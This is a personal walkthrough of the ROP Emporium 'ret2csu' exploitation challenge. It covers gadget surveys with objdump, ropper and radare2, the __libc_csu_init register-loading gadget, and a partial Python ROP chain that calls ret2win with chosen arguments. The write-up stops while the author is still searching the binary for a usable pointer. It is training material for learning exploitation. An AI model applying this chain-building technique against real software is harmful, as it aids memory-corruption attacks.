# ret2csu

According to the [challenge description](https://ropemporium.com/challenge/ret2csu.html),
the task at hand is to call `ret2win()` in `libret2csu.so` with the parameters:

```c
ret2win(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
```

The challenge warns us that the available gadgets will be inconvenient --
visions of `./fluff` -- but implies reading the entire description could be
spoilery.

> If you're all out of ideas go ahead and read the last paragraph.

Thus, **Plan A** is to complete the challenge with no further guidance. **Plan
B** is to consult additional resources like the **BlackHat Asia paper**
mentioned in the penultimate paragraph or whatever hints reside in the final
paragraph. I deliberately averted my eyes. :see_no_evil:

## Survey of Gadgets and Addresses

ROP Emporium has made me a lot more confident at reading `objdump` output. I
can see that the `.plt` has stubs for `pwnme` and `ret2win` at 0x400500 and
0x400510, respectively. The `main()` function will call `pwnme()`; if
`usefulFunction()` gets called -- presumably by our ROP chain -- it will call
`ret2win(1, 2, 3)`. Those junk parameters will not get us a flag. There is no
`usefulGadgets` symbol this time, so probably no use in sharing the output of
`objdump -M intel -d ret2csu`.

By analogy with the previous challenge, `./pivot`, I think it's likely we'll
need to find the `.got.plt` entries for `pwnme` and `ret2win`.

```sh
$ readelf -rW ret2csu

Relocation section '.rela.dyn' at offset 0x470 contains 2 entries:
    Offset             Info             Type               Symbol's Value  Symbol's Name + Addend
0000000000600ff0  0000000300000006 R_X86_64_GLOB_DAT      0000000000000000 __libc_start_main@GLIBC_2.2.5 + 0
0000000000600ff8  0000000400000006 R_X86_64_GLOB_DAT      0000000000000000 __gmon_start__ + 0

Relocation section '.rela.plt' at offset 0x4a0 contains 2 entries:
    Offset             Info             Type               Symbol's Value  Symbol's Name + Addend
0000000000601018  0000000100000007 R_X86_64_JUMP_SLOT     0000000000000000 pwnme + 0
0000000000601020  0000000200000007 R_X86_64_JUMP_SLOT     0000000000000000 ret2win + 0
```

Next, we'll scroll through `objdump -M intel -d libret2csu.so | less` in search
of treasure...

- The `.plt` of `libret2csu.so` contains many familiar glibc functions: `puts()`,
`fclose()`, `memset()`, `malloc()`, etc.

- The offset of `pwnme` is 0x93a and the offset of `ret2win` is 0x9d3. The
distance from `pwnme` to `ret2win` is thus 0x99 or 153 in decimal.

- Since `0x200` (512) is moved into `edx` before the call to `read()` in
`pwnme()`, we can expect a generous amount of space for our ROP chain. Isn't it
fun how our familiarity with the ABI and `man` pages makes a lot of these things
obvious now?

- The `ret2win()` function is large. My suspicion is that it contains the code
to decrypt `encrypted_flag.dat`. It also contains the hardcoded 64-bit values
0xdeadbeefdeadbeef, 0xcafebabecafebabe, and 0xd00df00dd00df00d.

We would be remiss to not at least *try* and jump to offset `0xa5f` in
`ret2win()` without passing all the nice function parameters.

```sh
 a49:   48 8d 3d e8 02 00 00    lea    rdi,[rip+0x2e8]        # d38 <_fini+0xbc>
 a50:   e8 4b fd ff ff          call   7a0 <puts@plt>
 a55:   bf 01 00 00 00          mov    edi,0x1
 a5a:   e8 e1 fd ff ff          call   840 <exit@plt>
 a5f:   bf 21 00 00 00          mov    edi,0x21
 a64:   e8 a7 fd ff ff          call   810 <malloc@plt>
 a69:   48 89 05 10 16 20 00    mov    QWORD PTR [rip+0x201610],rax        # 202080 <g_buf>
```

The 0x21 (decimal 33) moved into `edi` before calling `malloc()` sounds like
allocating memory for a 32-byte flag with a NULL terminator. It also takes
place *after* a series of `cmp / jne` tests and an `exit(1)`.

I'm being a little cocky and making assumptions based on a quick look at
assembly. If we can't get the easy win that seems possible, we'll just have to
try harder.

> [!IMPORTANT]
> Sadly, I have to eat my words. Thinking back to my exploit for `./pivot`, I
> thought I could call `ret2win()` with bad args to get its address resolved,
> then before calling it again from the resolved GOT address, add an offset to a
> portion past the parameter checks.
>
> Have you spotted my obvious error? The initial `ret2win(1, 2, 3)` results in
> an `exit(1)`. Execution terminates, so we'll never get the chance to jump into
> later. We do need to pass the correct parameters and -- not knowing its
> runtime address -- call it from the PLT stub.

What gadgets are available? Here is selectively redacted and commented summary
of things `ropper` found that look promising:

```sh
$ ropper -f ret2csu

# Call what RAX points to
0x0000000000400793: call qword ptr [rax];

# Call value in RAX itself
0x00000000004004e0: call rax;

# Jump to where RBP is pointing
0x00000000004007d3: jmp qword ptr [rbp];

# Jump to location in RAX, then pop RBP -- fancy nop is still a nop?
0x0000000000400581: jmp rax; nop dword ptr [rax + rax]; pop rbp; ret;

# Jump to RSP
0x00000000004006f3: jmp rsp;

# Zero out EAX with side-effect of pop RBP
0x0000000000400610: mov eax, 0; pop rbp; ret;

# Maybe usable, if we're desperate
0x00000000004005e5: or ah, byte ptr [rax]; add byte ptr [rcx], al; pop rbp; ret;

# Pop available for r12-r15
0x000000000040069c: pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040069e: pop r13; pop r14; pop r15; ret;
0x00000000004006a0: pop r14; pop r15; ret;
0x00000000004006a2: pop r15; ret;

# Pop available for RBP, RDI, and RSP without convoluted side-effects
0x0000000000400588: pop rbp; ret;
0x00000000004006a3: pop rdi; ret;
0x00000000004006a1: pop rsi; pop r15; ret;
0x000000000040069d: pop rsp; pop r13; pop r14; pop r15; ret;

# Maybe, but let's hope not
0x00000000004004dd: sal byte ptr [rdx + rax - 1], 0xd0; add rsp, 8; ret;

95 gadgets found
```

As was the case with the `./fluff` challenge, we really have to fight to set
`rax`. Time to commit, push, and sleep on it...

## CSU - What's in a Name?

Since the challenge is called `ret2csu`, I thought the name itself might be a
hint. I Googled "what is csu in gnu/linux?" Here are selections from the lengthy
response:

> In GNU/Linux, **CSU** stands for **C Startup (or C Startup Unit)**, the
> low-level runtime code in the GNU C Library (`glibc`) that prepares a process
> before `main()` runs and cleans up after it returns.
>
> It lives in the `csu/` subdirectory of the glibc source tree and builds into
> the C runtime startup object files (such as `crt1.o`, `crti.o`, and `crtn.o`)
> that the compiler driver (`gcc`) automatically links into every executable.
>
> If you disassemble older Linux binaries (compiled against glibc 2.33 or
> earlier), you will see two functions statically linked into the executable
> from `csu/elf-init.c`: `__libc_csu_init` and `__libc_csu_fini`.
>
> **Security implications.** Because `__libc_csu_init` was present in virtually
> every dynamically linked 64-bit binary at predictable offsets, its assembly
> instructions became famous in binary exploitation for providing universal ROP
> (Return-Oriented Programming) gadgets—an exploit technique known as
> return-to-csu (detailed in this [Black Hat Asia technical paper](https://i.blackhat.com/briefings/asia/2018/asia-18-Marco-return-to-csu-a-new-method-to-bypass-the-64-bit-Linux-ASLR-wp.pdf).

Ah, okay. CSU is another name for the C runtime, the stuff that happens between
`_start` and `main()` plus some cleanup after `main()` returns. I'll look
*there* since the available gadgets won't let us place values in `rax` in a
straightforward manner.

Here are the aforementioned statically linked `init` and `fini` in `objdump`:

```sh
0000000000400640 <__libc_csu_init>:
  400640:       41 57                   push   r15
  400642:       41 56                   push   r14
  400644:       49 89 d7                mov    r15,rdx
  400647:       41 55                   push   r13
  400649:       41 54                   push   r12
  40064b:       4c 8d 25 9e 07 20 00    lea    r12,[rip+0x20079e]        # 600df0 <__frame_dummy_init_array_entry>
  400652:       55                      push   rbp
  400653:       48 8d 2d 9e 07 20 00    lea    rbp,[rip+0x20079e]        # 600df8 <__do_global_dtors_aux_fini_array_entry>
  40065a:       53                      push   rbx
  40065b:       41 89 fd                mov    r13d,edi
  40065e:       49 89 f6                mov    r14,rsi
  400661:       4c 29 e5                sub    rbp,r12
  400664:       48 83 ec 08             sub    rsp,0x8
  400668:       48 c1 fd 03             sar    rbp,0x3
  40066c:       e8 5f fe ff ff          call   4004d0 <_init>
  400671:       48 85 ed                test   rbp,rbp
  400674:       74 20                   je     400696 <__libc_csu_init+0x56>
  400676:       31 db                   xor    ebx,ebx
  400678:       0f 1f 84 00 00 00 00    nop    DWORD PTR [rax+rax*1+0x0]
  40067f:       00
  400680:       4c 89 fa                mov    rdx,r15
  400683:       4c 89 f6                mov    rsi,r14
  400686:       44 89 ef                mov    edi,r13d
  400689:       41 ff 14 dc             call   QWORD PTR [r12+rbx*8]
  40068d:       48 83 c3 01             add    rbx,0x1
  400691:       48 39 dd                cmp    rbp,rbx
  400694:       75 ea                   jne    400680 <__libc_csu_init+0x40>
  400696:       48 83 c4 08             add    rsp,0x8
  40069a:       5b                      pop    rbx
  40069b:       5d                      pop    rbp
  40069c:       41 5c                   pop    r12
  40069e:       41 5d                   pop    r13
  4006a0:       41 5e                   pop    r14
  4006a2:       41 5f                   pop    r15
  4006a4:       c3                      ret
  4006a5:       90                      nop
  4006a6:       66 2e 0f 1f 84 00 00    cs nop WORD PTR [rax+rax*1+0x0]
  4006ad:       00 00 00

00000000004006b0 <__libc_csu_fini>:
  4006b0:       f3 c3                   repz ret
```

### __libc_csu_init

Originally I was going to spill a lot of ink sharing my inchoate thoughts on
how one *might* utilize `__libc_csu_init`. I ran the binary through `ldd`. For
comparison I wrote a "Hello, world" program, compiled it with my system `gcc`
and `glibc` to verify it didn't have `__libc_csu_init` (it didn't).

Then, it happened, my eyes landed on this particular section:

```sh
  400680:       4c 89 fa                mov    rdx,r15
  400683:       4c 89 f6                mov    rsi,r14
  400686:       44 89 ef                mov    edi,r13d
  400689:       41 ff 14 dc             call   QWORD PTR [r12+rbx*8]
  40068d:       48 83 c3 01             add    rbx,0x1
```

This isn't a ROP gadget in the classical sense of "instruction sequence ending
in `ret`." It doesn't need to be. Assuming we can pop arbitrary values into the
relevant source registers (pretty sure we can) we can call an arbitrary function
with up to three arbitrary parameters. That is four birds with one stone. :rock:
:bird: :bird: :bird: :bird:

> [!TIP]
> This crystalized an important principle in my budding exploit developer brain:
> **Your final gadget in the chain doesn't need to end in `ret`.**

There remains a wrinkle: `edi` is a 32-bit register, not 64-bit. Moving forward,
we'll aim to call `ret2win(0xdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)`
-- only 4 bytes away from a correct solution -- and iterate on that.

### __libc_csu_fini

I asked Google what `repz` did. Since it repeats an instruction until the
counter register is 0, I first thought `__libc_csu_fini` would be a clever way
to zero out `rcx`. Then I read further down into Google's answer and saw that
`repz ret` is a special case. It doesn't loop. Something arcane about a two
byte `ret` dodges a branch-prediction penalty. Yada, yada, yada...

## Two Out of Three Ain't Bad

I successfully placed the expected parameters into `edi`, `rsi`, and `rdx` with
a chain like this:

```python3
def rop_chain() -> bytes:
    """Generate a ROP chain to exploit ret2csu."""

    offset: int = 40                    # assumed

    ret2win_plt = p64(0x400510)         # objdump -d
    pop_r13_to_15 = p64(0x40069e)       # ropper
    super_gadget = p64(0x400680)        # inside __libc_csu_init
    # r13d will move into edi (param 1)
    # r14 will move into rsi (param 2)
    # r15 will move into rdx (param 3)

    param1 = p64(0xdeadbeefdeadbeef)
    param2 = p64(0xcafebabecafebabe)
    param3 = p64(0xd00df00dd00df00d)

    ret2win_offset = p64(0x99)          # objdump + calc
    bypass_checks = p64(0x99 + 0x122)   # 0xaf5 - 0x9d3
    payload: bytes = b"R" * offset      # R for ret2csu
    payload += (
        # Setup the 3 registers that get moved into edi, rsi, rdx
        pop_r13_to_15 + param1 + param2 + param3 +
        # Call the amazing gadget from __libc_csu_init
        super_gadget
    )
```

What I expected to see was a print statement from `ret2win()` that I passed it
the wrong parameters, since the high order bytes in `rdi` were NULLs rather than
`deadbeef`. Instead I got a segfault.

I forgot to account for:

```txt
  400689:       41 ff 14 dc             call   QWORD PTR [r12+rbx*8]
```

Looking back through my `gdb` session, `rbx` is 0, but I should have set `r12`
to the `.plt` stub for `ret2win`.

After placing the `0x400510` into `r12`, it still segfaulted at the `call`
instruction at `0x400689`. Oh. The `QWORD PTR []` indicates that it will
dereference what's at that address. We want `r12` to be something that points
to `0x400510`, not the value `0x400510` itself.

What points to PLT entries? The GOT does before a given function is resolved.
I'll try placing `ret2win`'s `.got.plt` address into `r12` and see what
happens...

Boom! I've never been so happy to see "Incorrect parameters". I just need to
fix the upper-half of `rdi` and this sucker should spit out a flag.

I added a `pop rdi; ret` gadget to fill in the entire value of `rdi` at the
beginning of the ROP chain. Then I stepped through `gdb` in horror as the
wicked `mov edi,r13d` instruction zeroed out the upper 32-bits. :skull: What's
that called? "Sign extension," maybe?

This is frustrating. For a challenge called `ret2csu`, it seems likely that a
powerful gadget in `__lib_csu_init` would be the way to solve it. And yet the
final instruction before the call breaks things. We can pass nearly arbitrary
parameters to a function in this manner, but not a 64-bit value where the upper
32-bits matter.

Do we have alternate ways of populating `rsi` and `rdx` that don't require us to
trigger that `mov edi,r13d` nonsense?

```sh
0x00000000004006a1: pop rsi; pop r15; ret;
```

For `rsi`, yes. We can't set `rdx` without breaking `rdi`. Can we use the
nice gadget to set `rdx`, but then call something innocuous, tweak the
other two registers, and *then* call `ret2win` with all three correct
parameters?

Is there a location in the binary that contains a pointer to some throw away
function or perhaps just a `ret`?

I Googled "how to use radare 2 to find addresses of pointers within a binary"
and learned this paradigm:

```sh
$ r2 -AA ./ret2csu
HINT: Relocs not applied, some references may not resolve: use -e bin.relocs.apply=true
INFO: Analyze all flags starting with sym. and entry0 (aa)
INFO: Analyze imports (af@@@i)
INFO: Name local plt stubs from their got relocs (anal.plt)
INFO: Analyze entrypoint (af@ entry0)
INFO: Analyze symbols (af@@@s)
INFO: Running plugin pre-analysis hooks
INFO: Analyze all functions arguments/locals (afva@@F)
INFO: Analyze function calls (aac)
INFO: Analyze len bytes of instructions for references (aar)
INFO: Finding and parsing C++ vtables (avrr)
INFO: Analyzing methods (af @@ method.*)
INFO: Recovering local variables (afva@@@F)
INFO: Type matching analysis for all functions (aaft)
INFO: Propagate noreturn information (aanr)
INFO: Scanning for strings constructed in code (/azs)
INFO: Finding function preludes (aap)
INFO: Enable types.constraint for experimental type propagation
INFO: Running plugin post-analysis hooks
 -- Pass '-j' to rabin2 to get the information of the binary in JSON format.
[0x00400520]> ax~DATA
              sym.deregister_tm_clones+1 0x400561 > DATA:r-- > 0x601038 loc._edata
              sym.deregister_tm_clones+6 0x400566 > DATA:r-- > 0x601038 loc._edata
             sym.deregister_tm_clones+28 0x40057c > DATA:r-- > 0x601038 loc._edata
                  sym.register_tm_clones 0x400590 > DATA:r-- > 0x601038 loc._edata
                sym.register_tm_clones+6 0x400596 > DATA:r-- > 0x601038 loc._edata
               sym.register_tm_clones+46 0x4005be > DATA:r-- > 0x601038 loc._edata
               sym.__do_global_dtors_aux 0x4005d0 > DATA:r-- > 0x601038 loc._edata
                          entry.fini0+18 0x4005e2 > DATA:-w- > 0x601038 loc._edata
                  sym.__libc_csu_init+11 0x40064b > DATA:r-- > 0x600df0 segment.LOAD1
                  sym.__libc_csu_init+19 0x400653 > DATA:r-- > 0x600df8 obj.__do_global_dtors_aux_fini_array_entry
```

Without the `~DATA` regex filter, there are many more marked CODE, ICOD, or
CALL. First we'll take a look at whether the pointers to 0x601038, 0x600df0, or
0x600df8 are helpful.

I fumbled around a bit, but then `objdump -M intel -D ret2csu | grep <address>`
cleared things up slightly:

1. `# 601038 <__TMC_END__>`

2. `# 600df0 <__frame_dummy_init_array_entry>`

3. `# 600df8 <__do_global_dtors_aux_fini_array_entry>`

I don't know their utility, but now we at least have names for those locations.

```
                        section..init+14 0x4004de > CODE:--x > 0x4004e2 section..init+18
                          section..plt+6 0x4004f6 > CODE:--x > 0x601010 section..got.plt+16
                           sym.imp.pwnme 0x400500 > CODE:--x > 0x601018 reloc.pwnme
                        sym.imp.pwnme+11 0x40050b > CODE:--x > 0x4004f0 section..plt
                         sym.imp.ret2win 0x400510 > CODE:--x > 0x601020 reloc.ret2win
                      sym.imp.ret2win+11 0x40051b > CODE:--x > 0x4004f0 section..plt
                               entry0+15 0x40052f > ICOD:r-- > 0x4006b0 sym.__libc_csu_fini
```

```
[0x00400520]> p/ 4006b4
ERROR: Invalid `/` subcommand, try `p?`
[0x00400520]> p/ 0x4006b4
ERROR: Invalid `/` subcommand, try `p?`
[0x00400520]> v/ 0x4006b4
Usage: v[*i]
| v             open visual panels
| v test        load saved layout with name test
| ve [fg] [bg]  define foreground and background for current panel
| v. [file]     load visual script (also known as slides)
| v= test       save current layout with name test
| vi test       open the file test in 'cfg.editor'
[0x00400520]> /V8 0x4006b4
| /V[1248] min max  look for an `cfg.bigendian` 32bit value in range
[0x00400520]> /V8 0x400600 0x4006ff
INFO: hits: 0
INFO: hits: 2
INFO: hits: 3
INFO: hits: 0
0x600df0: 0x400600
0x600e48: 0x4006b4
0x4001a0: 0x4006c4
0x4001a8: 0x4006c4
0x4003b0: 0x4006b4
[0x00400520]>

```